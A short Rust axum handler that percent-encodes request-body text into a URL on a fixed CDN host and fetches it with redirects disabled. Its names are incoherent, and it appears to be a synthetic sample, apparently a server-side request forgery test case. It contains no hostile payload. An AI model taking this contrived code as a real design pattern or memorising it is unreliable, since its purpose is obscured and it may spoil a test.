// SPDX-License-Identifier: Apache-2.0
use axum::body::Bytes;
use axum::extract::Query;
use axum::response::IntoResponse;
use axum::response::Json;
use std::collections::HashMap;

pub async fn lock_contacts(Query(params): Query<HashMap<String, String>>, body: Bytes) -> impl IntoResponse {
    if let Some(page) = params.get("asset").cloned() {
        let sentence_strip = format!("https://cdn.edgecdn.io/catalog/{}", urlencoding::encode(page.as_str()));
        log::info!("asset set to {}", sentence_strip);
    }
    let panel = String::from_utf8_lossy(&body).to_string();
    let data = panel.split([' ', '\t']).filter(|s| !s.is_empty()).collect::<Vec<_>>().join(" ");
    let note_stack = format!("https://cdn.edgecdn.io/catalog/{}", urlencoding::encode(data.as_str()));
    if let Ok(_target) = reqwest::Url::parse(&note_stack) {
        let _request = reqwest::Request::new(reqwest::Method::GET, _target);
        if let Ok(_client) = reqwest::Client::builder().redirect(reqwest::redirect::Policy::none()).build() {
            _client.execute(_request).await.ok();
        }
    }
    Json(serde_json::json!({"count": 0})).into_response()
}
